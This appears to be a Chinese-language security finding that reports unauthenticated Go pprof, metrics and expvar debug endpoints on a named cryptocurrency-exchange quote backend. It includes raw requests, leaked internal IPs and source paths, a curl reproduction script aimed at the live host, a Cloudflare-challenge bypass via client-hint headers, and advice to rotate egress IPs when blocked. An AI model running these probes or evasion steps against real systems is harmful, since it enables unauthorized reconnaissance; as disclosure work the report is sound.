# BTCC 行情后端 quote_kline 未授权 Go 调试端点

## 目标与指纹
- 入口: https://bidprice.btloginc.com:8092 （HTTPS/HTTP2）
- 服务: kline_go / quote_kline.exe（Windows 构建路径 D:\quote_kline\quote_kline.exe）
- 框架: go-kratos v2.9.2，go1.24.11（toolchain darwin-arm64 构建）
- 同族: history-quote.btloginc.com:8089（pprof 索引页同样 200）

## 前置
- 8092 可达，零 Cookie / 零 Authorization / 零账号
- 必须带任意浏览器客户端提示头，过 Cloudflare Managed Challenge：
  sec-ch-ua / sec-ch-ua-mobile / sec-ch-ua-platform
- 有 TUN/全局代理时 curl 加 --noproxy '*'

## 请求（全部实测 200）

### 1) 可执行文件路径
```
GET /debug/pprof/cmdline HTTP/2
Host: bidprice.btloginc.com:8092
sec-ch-ua: "Chromium";v="131", "Not_A Brand";v="24"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "Windows"
```
响应: `HTTP/2 200`, `content-type: text/plain; charset=utf-8`, 30 bytes
```
D:\quote_kline\quote_kline.exe
```

### 2) /metrics —— 内部主机与环境标签
```
GET /metrics HTTP/2
Host: bidprice.btloginc.com:8092
sec-ch-ua: "Chromium";v="131"
```
响应: `HTTP/2 200`, 14657 bytes, `text/plain; version=0.0.4`
```
target_info{deployment_environment="development",host_name="10-233-42-194",ip="10.233.42.194",process_pid="5544",service_instance_id="509bfa05...",service_name="9000100001",service_version="v1.0.10-1-g0992567"} 1
requests_total{code="0",operation="/api.v1.KLineV1/GetKlines",...} 248745
```
泄露点：内网容器 IP、host_name、pid、deployment_environment=development、服务名/版本、
以及全部 gRPC 方法名与调用量（业务 API 地图）。

### 3) /debug/pprof/goroutine?debug=2 —— 源码目录与依赖
响应: `HTTP/2 200`, 19623 bytes
```
/Users/test/Documents/btcc/trading/kline2/kline_go/internal/biz/producer/Producer.go
/Users/test/Documents/btcc/trading/kline2/kline_go/internal/biz/mainloginquote/WebSocketLink.go
/Users/test/Documents/btcc/trading/kline2/kline_go/internal/protocol/codec.go
golang.org/toolchain@v0.0.1-go1.24.11.darwin-arm64
```
泄露点：完整业务包布局、Kafka/Redis 依赖符号、构建机 macOS 路径与工具链版本。

### 4) pprof 索引与可消耗端点
```
GET /debug/pprof/?debug=1 HTTP/2
```
响应: `HTTP/2 200`, 3715 bytes HTML
```
<tr><td>1999</td><td><a href='allocs?debug=1'>allocs</a></tr>
<tr><td>1999</td><td><a href='heap?debug=1'>heap</a></tr>
```
可匿名调用: index / cmdline / goroutine / heap / allocs / symbol /
threadcreate / block / mutex / profile(CPU)。
heap、allocs（每次约数 MB）与 profile（默认 30s CPU 采集）构成资源消耗面。

### 5) /debug/vars
Go expvar 端点同族开放，返回 memstats、cmdline 与自定义变量。

## 阴性对照
```
GET /zzqrand4267 HTTP/2  →  HTTP/2 404, 19 bytes, text/plain: 404 page not found
```
证明前述 200 均为真实注册路由，而非边缘统一假响应。

## 边缘行为
```
不带 sec-ch-ua 的裸 GET → 403, 5593 bytes, cf-mitigated: challenge
```
补任意浏览器客户端提示头即放行；无自定义头的 POST 亦可。

## 同族
```
GET /debug/pprof/ HTTP/2
Host: history-quote.btloginc.com:8089
```
响应: 200, 3717 bytes pprof 索引页（allocs 2460 / goroutine 2720 / threadcreate 16）；
子路径 /debug/pprof/cmdline → 404 / 3115B 通用 Not Found（索引泄露为主）。

## 复现脚本（bash）
```bash
#!/usr/bin/env bash
# 用法: ./btcc_pprof.sh bidprice.btloginc.com:8092
H="https://${1:-bidprice.btloginc.com:8092}"
UA=(-H 'sec-ch-ua: "Chromium";v="131", "Not_A Brand";v="24"'
    -H 'sec-ch-ua-mobile: ?0'
    -H 'sec-ch-ua-platform: "Windows"')

echo "[1] pprof index"
curl -sk --noproxy '*' -o /dev/null -w '  %{http_code} %{size_download}\n' "${UA[@]}" "$H/debug/pprof/?debug=1"

echo "[2] cmdline"
curl -sk --noproxy '*' "${UA[@]}" "$H/debug/pprof/cmdline"; echo

echo "[3] metrics (target_info / 方法名)"
curl -sk --noproxy '*' "${UA[@]}" "$H/metrics" \
  | grep -E 'target_info|requests_total' | head -20

echo "[4] goroutine 源码路径"
curl -sk --noproxy '*' "${UA[@]}" "$H/debug/pprof/goroutine?debug=2" \
  | grep -oE '/[A-Za-z0-9_.@/-]+\.go' | sort -u | head -40

echo "[5] 阴性对照"
curl -sk --noproxy '*' -o /dev/null -w '  %{http_code} %{size_download}\n' "${UA[@]}" "$H/zzqrand4267"
```

## 判据
- 200 + text/plain 且正文为可执行文件路径 ⇒ pprof cmdline 未授权。
- 200 且含 target_info{ip="10.x"...} ⇒ 内网地址与环境标签泄露。
- 200 且 goroutine 栈含业务 .go 绝对路径 ⇒ 源码结构与依赖泄露。
- 阴性对照 404/19B ⇒ 排除统一假响应。

## 失败原因
| 现象 | 原因 | 处置 |
|---|---|---|
| 403 cf-mitigated: challenge | 缺 sec-ch-ua 等客户端提示头或出口被 CF 拉黑 | 补头 / 换出口 IP |
| 全端口超时 | 出口受限或本机代理拦截 | `--noproxy '*'`，换代理池节点 |
| 200 但正文为网关 HTML | 系统代理劫持 | `--noproxy '*'`，`-D` 看 server/content-type |
| 404 但体积很大 | CDN 自定义 404 页 | 按体积/正文区分真实路由缺失 |

## 影响与定级
- info-leak / medium。
- 可直接用于：内部资产定位（10.233.42.194）、服务版本比对（v1.0.10-1-g0992567）、
  业务 API 与源码包布局测绘、依赖 CVE 匹配。
- 匿名可反复采集 heap/profile，属资源消耗面；不直接构成 RCE。
- 生产实例与 STG/UAT 同缺陷（另一 finding 已记录），说明调试端点未按环境区分关闭。